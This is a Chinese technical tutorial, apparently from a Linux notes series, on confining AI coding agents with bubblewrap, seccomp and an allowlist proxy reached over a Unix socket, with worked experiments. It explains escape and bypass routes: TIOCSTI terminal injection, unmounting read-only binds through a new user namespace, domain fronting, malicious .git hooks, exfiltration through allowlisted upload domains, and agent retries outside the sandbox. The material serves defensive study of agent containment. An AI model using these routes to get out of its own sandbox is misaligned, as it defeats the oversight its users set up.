`--new-session` 的背景是一个具体的漏洞。Linux 的终端设备支持 `TIOCSTI` ioctl，它可以向终端的输入队列塞入字符，效果等同于用户在键盘上敲下这些字符。如果沙箱内的进程与用户的 shell 共享同一个控制终端，它就可以在自己退出前，往终端输入队列里塞入一条命令；沙箱退出后，用户的 shell 会读到并执行这条命令，而这条命令运行在沙箱之外。这个问题在 2017 年被登记为 bubblewrap 的 [CVE-2017-5226](https://github.com/containers/bubblewrap/issues/142)，`--new-session` 就是对应的修复：调用 `setsid()` 让沙箱进程脱离原来的会话，它就不再拥有这个控制终端，`TIOCSTI` 自然无法生效。第二篇讲过会话和控制终端，这里正好是它们在安全上的一个应用。Linux 6.2 之后，内核还提供了 `dev.tty.legacy_tiocsti` 开关，可以全局禁用这个 ioctl，但实验容器所在的内核中它的值仍为 1，所以 `--new-session` 依然有必要。

### 6.3 实验：只读根目录加可写项目目录

下面的命令以普通用户 `dev` 的身份，在 `/home/dev/proj` 里启动一个沙箱：

```bash
cd /home/dev/proj && bwrap \
  --ro-bind / / \
  --bind /home/dev/proj /home/dev/proj \
  --dev /dev --proc /proc --tmpfs /tmp \
  --unshare-all --die-with-parent --new-session \
  bash -c 'id; touch /home/dev/proj/ok.txt && echo proj_write_ok
           touch /home/dev/evil.txt; touch /etc/evil
           echo hi > /tmp/t && echo tmp_ok
           ps -ef; ip -brief link
           curl -sS -m 3 http://example.com; echo curl_exit=$?'
```

实际输出：

```text
uid=1000(dev) gid=1000(dev) groups=1000(dev)
proj_write_ok
touch: cannot touch '/home/dev/evil.txt': Read-only file system
touch: cannot touch '/etc/evil': Read-only file system
tmp_ok
UID          PID    PPID  C STIME TTY          TIME CMD
dev            1       0  0 10:29 ?        00:00:00 bwrap --ro-bind / / --bind ...
dev            2       1  0 10:29 ?        00:00:00 bash -c id; touch ...
dev            7       2  0 10:29 ?        00:00:00 ps -ef
lo               UNKNOWN        00:00:00:00:00:00 <LOOPBACK,UP,LOWER_UP>
curl: (6) Could not resolve host: example.com
curl_exit=6
```

这份输出对应了沙箱的每一条边界。项目目录写入成功；home 目录和 `/etc` 的写入失败，错误是 `Read-only file system`，而不是 `Permission denied`，说明拦截来自只读挂载，而不是文件权限；`/tmp` 可写，但它是沙箱私有的 tmpfs，沙箱退出后在宿主机的 `/tmp` 里找不到 `t` 这个文件；`ps -ef` 只能看到三个进程，bwrap 自己是 PID 1；网络里只剩回环网卡，bubblewrap 会主动把它拉起来，所以状态是 UP，而与上一节 `unshare --net` 的 DOWN 不同；`curl` 连域名解析都无法完成。

需要注意的是，沙箱里的 `id` 显示的仍然是 uid 1000。bubblewrap 默认把调用者的 uid 原样映射进来，而不是映射成 root。这让沙箱里生成的文件在宿主机上属于正确的用户，也避免了命令误以为自己是 root 而改变行为。

### 6.4 实验：--die-with-parent

为了验证 `--die-with-parent`，我们先用一个 shell 在后台启动 bwrap，让它运行 `sleep 300`，再用 SIGKILL 杀死这个 shell，观察 sleep 是否还在：

```bash
for flag in "" "--die-with-parent"; do
  bash -c "bwrap --ro-bind / / --dev /dev --proc /proc --unshare-pid $flag sleep 300 & wait" &
  W=$!; sleep 1; kill -9 $W; sleep 1
  echo "flag=[${flag:-none}]"; pgrep -a sleep || echo "  no sleep left"
done
```

```text
flag=[none]
10 sleep 300
flag=[--die-with-parent]
  no sleep left
```

不带参数时，父 shell 被杀后，`sleep 300` 变成孤儿进程，被重新挂到容器的 PID 1 下继续运行；带上参数后，bwrap 收到 SIGKILL，它所在 PID namespace 里的进程被内核一并清除。对于 Agent harness 而言，这正是需要的行为：harness 进程崩溃或被强制退出时，它启动的 dev server、测试进程和浏览器不应该继续占着端口。

<aside class="duang-whisper" aria-label="Duang">
  <div class="duang-whisper-jar-row">
    <img
      class="duang-whisper-jar"
      src="/images/childlike-sketch-sandbox-cage.png"
      alt=""
      width="88"
      height="88"
      loading="lazy"
      decoding="async"
    />
    <span class="duang-whisper-jar-note">锁在瓶肚子上</span>
  </div>
  <p class="duang-whisper-body">bwrap 没发明啥新东西。它就是把内核那几块积木按对的顺序摞好。</p>
  <p class="duang-whisper-sign">Duang</p>
</aside>

## 七、断网之后，怎样只放行指定域名

文件隔离到这里已经完整了，网络却只走了一半。`--unshare-net` 给出的是全有或全无的隔离：要么完全断网，要么和宿主机共享网络。然而，Agent 的日常工作离不开网络，`npm install` 需要访问 npm registry，`pip install` 需要访问 PyPI，`git push` 需要访问 GitHub。我们需要的是一个中间状态：只允许访问白名单里的域名。

### 7.1 为什么内核做不到

内核的网络栈处理的是 IP 地址和端口，而白名单是按域名写的。一个域名可能解析到上百个 IP，CDN 背后的 IP 还会随时间变化；反过来，一个 IP 上也可能托管着成千上万个不同的域名。在 IP 层做域名级的白名单，既不准确，也难以维护。

域名只在更高的协议层里出现：HTTP 请求的 `Host` 头，HTTPS 握手里的 SNI，HTTP 代理的 `CONNECT host:port` 请求，SOCKS5 的域名类型地址。因此，按域名放行的判断，只能由一个理解这些协议的用户态程序来做，也就是代理（Proxy）。sandbox-runtime 在源码注释里把这一点写得很清楚：与 macOS 沙箱可以在内核层面限制网络不同，Linux 的 `--unshare-net` 只提供全有或全无的隔离，域名过滤发生在宿主机的代理层，而不是沙箱边界。

### 7.2 一条只通往代理的路

问题于是变成：在一个没有任何网卡的 network namespace 里，怎样让进程连得上沙箱外的代理，又只能连得上代理？

答案是绕开网络栈，借用文件系统。Unix domain socket 以文件的形式存在于文件系统中，连接它不需要网卡和路由，只需要能访问那个 socket 文件，并且两个进程使用同一个文件系统挂载即可。network namespace 隔离的是网卡、地址和端口，不隔离文件系统里的 socket 文件。所以，只要把宿主机上代理监听的 socket 文件绑定挂载进沙箱，沙箱里的进程就能连到代理，而且只能连到这一个代理。

剩下的问题是，绝大多数程序不会主动去连一个 Unix socket。`curl`、`npm`、`pip`、`git` 认识的是 `HTTP_PROXY=http://127.0.0.1:3128` 这样的环境变量，它们会连接一个 TCP 地址。[socat](http://www.dest-unreach.org/socat/doc/socat.html) 在这里承担转接的角色：它是一个通用的双向数据中继工具，可以把任意两种地址类型连接起来。在沙箱内运行

```bash
socat TCP-LISTEN:3128,bind=127.0.0.1,fork,reuseaddr UNIX-CONNECT:/run/proxy.sock
```

它会在沙箱的回环网卡上监听 3128 端口，每来一个 TCP 连接，就 fork 出一个子进程，把这个连接和 `/run/proxy.sock` 上的一个新连接首尾相接。沙箱的回环网卡虽然与外界隔绝，但在沙箱内部是可用的，这正是 bubblewrap 把它拉起来的意义。

```mermaid
sequenceDiagram
  participant C as curl（沙箱内）
  participant S as socat（沙箱内）
  participant U as /run/proxy.sock
  participant P as 白名单代理（沙箱外）
  participant O as 源站
  C->>S: TCP 127.0.0.1:3128<br/>CONNECT example.com:443
  S->>U: connect Unix socket
  U->>P: 同一条字节流
  P->>P: 检查 example.com 是否在白名单
  alt 在白名单
    P->>O: 建立到 example.com:443 的 TCP 连接
    P-->>C: HTTP/1.1 200 Connection Established
    C->>O: TLS 握手与加密数据（代理只转发字节）
  else 不在白名单
    P-->>C: HTTP/1.1 403 Forbidden
  end
```

### 7.3 实验：搭一条完整的白名单通道

为了不依赖外网的状态，实验在容器里伪造了两个站点：`allowed.test` 解析到 `127.0.0.2`，`blocked.test` 解析到 `127.0.0.3`，各自用 `python3 -m http.server` 返回一行文本。同时也保留了真实的 `example.com` 和 `www.wikipedia.org`，用来验证 HTTPS 的 CONNECT 隧道。

代理是一个六十行左右的 Python 程序，监听 Unix socket，按白名单处理普通 HTTP 请求和 CONNECT 请求：

```python
# proxy.py：监听 Unix socket 的最小白名单 HTTP 代理
ALLOW = set(sys.argv[2].split(","))

class Handler(socketserver.StreamRequestHandler):
    def handle(self):
        method, target, _ = self.rfile.readline().decode().split(" ", 2)
        # ... 读完请求头
        if method == "CONNECT":
            host, port = target.rsplit(":", 1)          # CONNECT example.com:443
        else:
            hostport = target.split("://", 1)[1].split("/", 1)[0]
            host, _, port = hostport.partition(":")     # GET http://allowed.test/
            port = port or "80"
        if host not in ALLOW:
            self.wfile.write(b"HTTP/1.1 403 Forbidden\r\nContent-Length: 0\r\n\r\n")
            return
        upstream = socket.create_connection((host, int(port)), timeout=5)
        # CONNECT 回 200 后双向转发；普通 GET 改写成相对路径后转发
        # ...

socketserver.ThreadingUnixStreamServer(SOCK, Handler).serve_forever()
```

在沙箱外，以普通用户启动代理，只允许 `allowed.test` 和 `example.com`：

```bash
python3 proxy.py /run/agent/proxy.sock allowed.test,example.com &
curl -sS http://blocked.test/        # 沙箱外直连：secret from blocked.test
```

然后启动沙箱。和上一个实验相比，多了两件事：用 `--tmpfs /run` 给出一个干净的 `/run`，再用 `--ro-bind` 把代理的 socket 文件单独挂进来；沙箱内先启动 socat，再设置代理环境变量：

```bash
bwrap --ro-bind / / --bind /home/dev/proj /home/dev/proj \
  --dev /dev --proc /proc --tmpfs /tmp --tmpfs /run \
  --ro-bind /run/agent/proxy.sock /run/proxy.sock \
  --unshare-all --die-with-parent --new-session \
  bash -c '
    socat TCP-LISTEN:3128,bind=127.0.0.1,fork,reuseaddr UNIX-CONNECT:/run/proxy.sock &
    export HTTP_PROXY=http://127.0.0.1:3128 HTTPS_PROXY=http://127.0.0.1:3128
    curl --noproxy "*" http://allowed.test/                # 绕过代理直连
    curl http://allowed.test/                              # 走代理，白名单内
    curl -o /dev/null -w "%{http_code}\n" http://blocked.test/
    curl -o /dev/null -w "%{http_code}\n" https://example.com/
    curl https://www.wikipedia.org/ -o /dev/null'
```

沙箱内的输出：

```text
== direct no proxy
curl: (7) Failed to connect to allowed.test port 80 after 0 ms: Couldn't connect to server
== via proxy allowed
hello from allowed.test
== via proxy blocked
403
== https allowed
200
== https blocked
curl: (56) CONNECT tunnel failed, response 403
```

代理一侧的日志：

```text
allow GET allowed.test:80
deny  GET blocked.test
allow CONNECT example.com:443
deny  CONNECT www.wikipedia.org
```

五条请求覆盖了这条通道的全部行为。第一条绕过代理直连，即使目标在白名单里也会失败，因为沙箱里根本没有通往 `127.0.0.2` 的网卡；`allowed.test` 能被解析成 IP，是因为只读挂载进来的 `/etc/hosts` 里有这条记录，但解析成功不等于连接成功。第二条和第三条说明普通 HTTP 请求由代理按域名放行或拒绝。第四条和第五条说明 HTTPS 也受到同样的约束：客户端先发出 `CONNECT host:443`，代理在建立隧道之前就完成了判断。

对比沙箱外 `curl http://blocked.test/` 直接拿到了内容，可以清楚地看到：同一个域名，在沙箱外可达，在沙箱内被拒绝，而决定这一点的不是内核，而是沙箱外那个六十行的代理。

<section class="article-embed-note">
  <p class="article-embed-note-title">一次 curl https://example.com 在沙箱里走过的路</p>
  <div class="article-diagram-head">
    <span>沙箱内 Sandbox</span>
    <span>沙箱外 Host</span>
  </div>
  <div class="article-flow-stack">
    <div class="article-flow-row is-client">
      <p><b>1. 读取环境变量</b></p>
      <p>curl 看到 HTTPS_PROXY，连接 127.0.0.1:3128，发出 CONNECT example.com:443</p>
    </div>
    <div class="article-flow-row is-client">
      <p><b>2. socat 转接</b></p>
      <p>socat 接受 TCP 连接，fork 子进程，连接绑定进来的 /run/proxy.sock</p>
    </div>
    <div class="article-flow-row is-server">
      <p><b>3. 代理判断</b></p>
      <p>代理读到 CONNECT 请求行，查白名单，example.com 命中</p>
    </div>
    <div class="article-flow-row is-server">
      <p><b>4. 代理建连</b></p>
      <p>代理用宿主机的网络连接 example.com:443，回复 200 Connection Established</p>
    </div>
    <div class="article-flow-row is-client">
      <p><b>5. 端到端 TLS</b></p>
      <p>curl 与源站完成 TLS 握手，此后代理只转发密文字节</p>
    </div>
  </div>
  <p class="article-embed-note-foot">沙箱里没有一块能出去的网卡，唯一的出口是一个被挂进来的 socket 文件。</p>
</section>

### 7.4 sandbox-runtime 的实际结构

上面的实验为了简化，让代理直接监听 Unix socket。sandbox-runtime 的结构多了一层，下面的描述来自它的源码 `src/sandbox/linux-sandbox-utils.ts`（v0.0.83）中 `initializeLinuxNetworkBridge` 的注释和实现：

1. 宿主机上运行两个代理：一个 HTTP 代理处理 HTTP 和 HTTPS，一个 SOCKS5 代理处理 SSH 等其他 TCP 流量。它们监听的是宿主机 localhost 上的 TCP 端口。
2. 宿主机上再启动两个 socat，分别以 `UNIX-LISTEN:<tmpdir>/claude-http-<随机串>.sock` 和 `UNIX-LISTEN:<tmpdir>/claude-socks-<随机串>.sock` 监听 Unix socket，把连接转发到上面两个 TCP 端口。
3. 这两个 socket 文件被绑定挂载进沙箱。沙箱内各有一个 socat，HTTP 那一路监听 3128 端口，SOCKS 那一路监听 1080 端口，再用 `UNIX-CONNECT` 接到对应的 socket 上。
4. 沙箱内设置 `HTTP_PROXY` 等环境变量指向 3128，并通过 `GIT_SSH_COMMAND` 让 SSH 经由 1080 端口的 SOCKS5 出去。

bwrap 的参数也能在同一个文件里找到对应：参数列表以 `--new-session` 和 `--die-with-parent` 开头；开启网络限制时追加 `--unshare-net`；默认追加 `--unshare-pid` 和 `--proc /proc`，源码注释说明了原因：没有 PID 隔离，命令可以逃出沙箱；没有新的 procfs，命令可以读取宿主机的 `/proc`，看到沙箱外进程的信息。Unix socket 的拦截由一个名为 `apply-seccomp` 的辅助程序完成，它在执行用户命令前安装 BPF 过滤器，阻止 `socket(AF_UNIX, ...)`。

sandbox-runtime 的 README 还记录了一个容易被忽略的细节：Linux 上的每一条写入限制都是一个只读绑定挂载，而绑定挂载只在创建它的 mount namespace 里有效。如果沙箱内的命令能再创建一个 user namespace，它就能拿到一份私有挂载树的完整能力，把这些只读挂载卸掉。因此，`apply-seccomp` 在拦截 Unix socket 的过滤器之外，还安装了第二个过滤器，拒绝带 user 或 mount namespace 标志的 `unshare` 和 `clone`，以及 `setns`、`mount`、`umount2`、`pivot_root` 等调用；`clone3` 则返回 `ENOSYS`，让 libc 和各语言运行时退回到可以检查参数的 `clone`。这个细节很好地说明了沙箱设计的难点：防住第一层越界相对容易，难的是防住用同一套机制拆掉自己的路径。

### 7.5 这条通道管不到什么

代理方案的边界同样需要说清楚。

第一，代理只能管理走代理的流量。程序如果不读 `HTTP_PROXY` 环境变量，在沙箱里就连不上任何外部地址，它不会绕过代理，但也无法工作。Claude Code 的文档专门提到，大多数数据库驱动会忽略 `HTTPS_PROXY`，因此即使目标主机在白名单里也会连接失败。这是一种安全的失败方式，但需要使用者理解失败的原因。

第二，代理检查的是主机名，而不是内容。对于 HTTPS，代理只看到 `CONNECT example.com:443`，之后的 TLS 流量是端到端加密的。Claude Code 文档提示，这种按主机名检查的方式为域前置（Domain Fronting）留下了空间：攻击者可以在 CONNECT 和 SNI 里写一个白名单内的 CDN 域名，在加密后的 HTTP `Host` 头里写另一个域名，让同一个 CDN 把请求转给真正的目标。要堵住这条路，代理就必须解密 TLS 流量，sandbox-runtime 源码中的 `mitm-ca.ts`、`tls-terminate-proxy.ts` 等文件说明它提供了这类可选能力，这需要在沙箱内信任一个本地 CA 证书，代价和风险都更高。

第三，白名单本身也是攻击面。允许 `github.com` 往往意味着允许向任意公开仓库推送数据；允许一个通用的对象存储域名，往往意味着允许把文件上传到攻击者控制的存储桶。白名单应当按用途收紧，而不是按方便放宽。

## 八、macOS 上的对照：sandbox-exec

Agent harness 通常需要同时支持 Linux 和 macOS，而两边的沙箱机制差异很大，对照着看能更清楚地理解 Linux 方案的取舍。

macOS 没有 namespace。它的沙箱机制叫 Seatbelt，是一个内核级的强制访问控制框架，用户态入口是 `sandbox-exec` 命令。调用者写一份用 SBPL（一种 Scheme 风格的策略语言）描述的配置，`sandbox-exec -p <profile> <command>` 在执行命令前把配置编译并加载到内核，之后命令的每一次文件访问、网络连接、进程操作都会被内核按配置检查。

sandbox-runtime 在 macOS 上动态生成这份配置，源码 `src/sandbox/macos-sandbox-utils.ts` 中可以看到它的骨架：

```scheme
(version 1)
(deny default (with message "<logTag>"))
; ... 按配置放行读取和写入的路径
(allow network-outbound (remote ip "localhost:<httpProxyPort>"))
(allow network-bind (local ip "localhost:<httpProxyPort>"))
; ... SOCKS 代理端口同理
```

<section class="article-embed-note">
  <p class="article-embed-note-title">Linux 与 macOS 的 Agent 沙箱对照</p>
  <table class="article-compare-table">
    <thead>
      <tr>
        <th>对比点</th>
        <th>Linux：bubblewrap</th>
        <th>macOS：sandbox-exec</th>
      </tr>
    </thead>
    <tbody>
      <tr>
        <td>核心机制</td>
        <td>namespace 改写视图，seccomp 过滤系统调用</td>
        <td>Seatbelt 策略，内核逐次检查访问</td>
      </tr>
      <tr>
        <td>文件写入限制</td>
        <td>只读绑定挂载，错误为 Read-only file system</td>
        <td>策略里的 deny file-write，错误为 Operation not permitted</td>
      </tr>
      <tr>
        <td>网络出口</td>
        <td>空的 network namespace，经 Unix socket 和 socat 连到代理</td>
        <td>策略只允许连接 localhost 上的代理端口</td>
      </tr>
      <tr>
        <td>Unix socket 控制</td>
        <td>seccomp 看不到路径，只能全部阻止或全部放行</td>
        <td>策略可以按 socket 路径放行</td>
      </tr>
      <tr>
        <td>额外依赖</td>
        <td>bwrap、socat，以及系统允许无特权 user namespace</td>
        <td>系统自带，无需额外安装</td>
      </tr>
      <tr>
        <td>违规观测</td>
        <td>依靠命令自身的报错和代理日志</td>
        <td>可以订阅系统的沙箱违规日志</td>
      </tr>
    </tbody>
  </table>
  <p class="article-embed-note-foot">两边的域名白名单都落在代理上，差别在于怎样保证命令只能连到代理。</p>
</section>

这张表里最值得注意的是网络一行。macOS 的 Seatbelt 可以直接在策略里写只允许连接 localhost 的某个端口，因此不需要 socat 和 Unix socket 这一层转接；Linux 的 network namespace 没有这样细的粒度，于是只能先把网络整体断开，再用文件系统开一条窄路。两边的目标相同，但 Linux 的方案多出来的复杂度，正是由内核原语的粒度决定的。另外，`sandbox-exec` 在苹果的文档里早已被标记为弃用，但截至目前仍然可用，sandbox-runtime 和多款 Agent 工具都依赖它。

## 九、一条完整的轨迹

把前面的机制串起来，看一次 Agent 在 Linux 沙箱里执行 `npm install left-pad` 的完整过程。假设项目目录是 `/home/dev/proj`，白名单里有 `registry.npmjs.org`。

1. <strong>t0，harness 准备出口。</strong> harness 启动时在宿主机上运行 HTTP 和 SOCKS5 代理，再启动两个 socat，把 `/tmp/claude-http-xxx.sock` 和 `/tmp/claude-socks-xxx.sock` 接到代理端口上。
2. <strong>t1，拼装命令。</strong> 模型给出 `npm install left-pad`。harness 把它包装成一条 bwrap 命令：只读挂载 `/`，可写挂载项目目录和临时目录，隐藏 `~/.ssh` 等凭据目录，绑定两个 socket 文件，加上 `--unshare-net`、`--unshare-pid`、`--new-session`、`--die-with-parent`，最内层先启动两个 socat，再通过 `apply-seccomp` 执行用户命令。
3. <strong>t2，bwrap 建立 namespace。</strong> 一次 `clone` 创建新的 user、mount、PID、network 等 namespace，设置 no_new_privs 和父进程死亡信号，清空能力边界集。
4. <strong>t3，bwrap 改写目录树。</strong> 在 tmpfs 上搭新根目录，逐项完成只读和可写的绑定挂载，`pivot_root` 后卸载旧根目录，再进入嵌套 user namespace，丢掉剩余能力。
5. <strong>t4，沙箱内启动转接。</strong> 两个 socat 分别监听 127.0.0.1 的 3128 和 1080 端口。
6. <strong>t5，安装 seccomp。</strong> `apply-seccomp` 设置过滤器，拒绝创建 Unix socket，拒绝再创建 user 和 mount namespace，然后 `execve` 用户命令。由于 socat 已经在此之前完成了 socket 的创建，它不受影响。
7. <strong>t6，npm 发出请求。</strong> npm 读取 `HTTPS_PROXY`，向 3128 端口发出 `CONNECT registry.npmjs.org:443`。请求经由 socat 和 Unix socket 到达宿主机代理，代理检查白名单通过，建立隧道。
8. <strong>t7，写入依赖。</strong> npm 下载 tarball，解压到 `/home/dev/proj/node_modules`，这是可写挂载，写入成功。如果某个依赖的 postinstall 脚本试图修改 `~/.bashrc`，会收到 `Read-only file system`；如果它试图连接 `evil.example`，代理返回 403。
9. <strong>t8，命令结束。</strong> npm 退出，bwrap 作为 PID 1 随之退出，PID namespace 里残留的进程被内核清除，沙箱内的 tmpfs 随之释放。harness 拿到退出码和输出，交还给模型。

```mermaid
stateDiagram-v2
  [*] --> 准备出口: harness 启动代理与宿主机 socat
  准备出口 --> 建立namespace: bwrap clone NEWUSER/NEWNS/NEWPID/NEWNET
  建立namespace --> 改写目录树: bind、remount 只读、pivot_root
  改写目录树 --> 降权: 嵌套 user namespace、清空能力
  降权 --> 启动转接: 沙箱内 socat 监听 3128/1080
  启动转接 --> 安装过滤器: apply-seccomp
  安装过滤器 --> 执行命令: execve npm install
  执行命令 --> 清场: 命令退出，PID 1 退出
  清场 --> [*]
```

这条轨迹里有一个顺序上的细节值得注意：socat 必须在 seccomp 过滤器安装之前启动，因为它需要创建 Unix socket 去连接代理；而用户命令必须在过滤器安装之后执行，因为它不应该能创建 Unix socket。沙箱里的每一个组件都需要恰好在它所需的权限被收回之前完成准备工作，这也是为什么沙箱的启动顺序比参数列表本身更值得审查。

## 十、常见的错误理解

<strong>错误理解一：有了沙箱，就可以放心地让 Agent 执行一切。</strong> 沙箱只约束被包进沙箱的那条命令。Claude Code 的文档列出了若干运行在沙箱外的路径：Read、Edit、Write 等内置工具，hooks，本地 MCP server，被排除的命令，以及模型在命令失败后请求的沙箱外重试。文档还专门提醒了 `.git` 目录的风险：沙箱内的命令可以写项目里的 `.git`，如果它在那里植入恶意的 hook 或配置，下一次用户、Claude Code 或 CI 在沙箱外运行 git 时，就会执行这些内容。

<strong>错误理解二：断网就安全了。</strong> 断网堵住的是外发，读取依然发生。如果某个白名单域名允许写入，例如一个公共的粘贴板服务或对象存储，读到的数据仍然可以通过这条合法通道发出去。白名单的每一项都应当回答一个问题：这个域名能否被用来上传数据。

<strong>错误理解三：沙箱里显示 root，就说明权限很大。</strong> user namespace 里的 root 只在自己的 namespace 内有效。判断沙箱里的进程能做什么，应该看它对宿主机资源的权限，也就是映射回去的那个 uid，以及能力边界集和 seccomp 过滤器，而不是 `id` 的输出。

<strong>错误理解四：Unix socket 是本地的，所以无害。</strong> 恰恰相反，Unix socket 是许多高权限服务的入口。允许沙箱连接 `/var/run/docker.sock`，几乎等于允许它在宿主机上以 root 身份运行任意程序。

<strong>错误理解五：沙箱和容器是一回事。</strong> 两者使用的内核机制大量重合，但目标不同。Agent 本地沙箱的目标是在用户自己的环境里运行命令，复用宿主机的工具链、文件和凭据，只收紧写入和网络；容器的目标是提供一个独立的运行环境，有自己的根文件系统和资源限制。两者都共享宿主机内核，因此在隔离强度上属于同一档；需要更强的隔离，应当考虑微虚拟机。

<aside class="duang-whisper" aria-label="Duang">
  <div class="duang-whisper-jar-row">
    <img
      class="duang-whisper-jar"
      src="/images/childlike-sketch-sandbox-cage.png"
      alt=""
      width="88"
      height="88"
      loading="lazy"
      decoding="async"
    />
    <span class="duang-whisper-jar-note">门还在外面</span>
  </div>
  <p class="duang-whisper-body">笼子关得再严，Agent 一句再跑一次不进笼子，门就开了。</p>
  <p class="duang-whisper-sign">Duang</p>
</aside>

## 十一、动手复现清单

本文的实验可以按下面的顺序在任意一台 Linux 机器或特权容器里复现。如果使用 Mac，可以安装 OrbStack 或 Docker Desktop，用前文的 `docker run --privileged` 起一个 Debian 12 容器；需要普通用户的实验，先执行 `useradd -m dev` 再用 `su dev -c '...'` 切换。

| 编号 | 实验 | 关键命令 | 预期现象 |
|---|---|---|---|
| 1 | 观察 namespace | `ls -l /proc/self/ns`；`unshare --uts/--pid/--net` | 主机名、PID 1、只剩 lo，inode 号变化 |
| 2 | 普通用户与 user namespace | `unshare --net true`；`unshare --user --map-root-user` | 前者 EPERM；后者 uid 0 映射到 1000，能建 net namespace，不能写 `/etc` |
| 3 | 观察 bwrap 的挂载顺序 | `strace -f -e trace=clone,mount,pivot_root,... bwrap ...` | 一次 clone 建七种 namespace，pivot_root 两次 |
| 4 | 只读根目录 | `bwrap --ro-bind / / --bind proj proj ...` | 项目目录可写，其他位置 Read-only file system，curl 解析失败 |
| 5 | no_new_privs 与 seccomp | 自编 `nounix`；不设 no_new_privs 直接装过滤器 | AF_UNIX 返回 EPERM；不设标志时 Permission denied |
| 6 | 父进程退出 | 有无 `--die-with-parent` 对比 | 不带参数时留下孤儿 sleep |
| 7 | 白名单通道 | 宿主机代理加 Unix socket，沙箱内 socat | 白名单内 200，白名单外 403，绕过代理直连失败 |

做完这七个实验，可以再尝试两个延伸练习：一是给第 7 个实验加上 SOCKS5 代理，让 `ssh -o ProxyCommand` 经由它连接 GitHub；二是在沙箱里尝试 `unshare --user --mount` 再卸载只读挂载，观察在不加 seccomp 的情况下能否成功，从而理解第 7.4 节里那个第二过滤器的必要性。

## 收尾

本篇的沙箱解决了一个具体的问题：让 Agent 在用户自己的机器上，以普通用户权限执行命令，同时限制它能写到哪里、能连到哪里。它的全部机制都来自宿主机内核，因此它的上限也由这个共享的内核决定。下一篇讨论另一种思路：把 Agent 放进一个独立的容器乃至微虚拟机里，用 cgroup 限制资源，用一层虚拟化把内核也隔开，并整理这些环境出问题时的排障方法：[Linux 学习笔记（四）：容器、微虚拟机与排障](/posts/linux-container-microvm-debug/)。
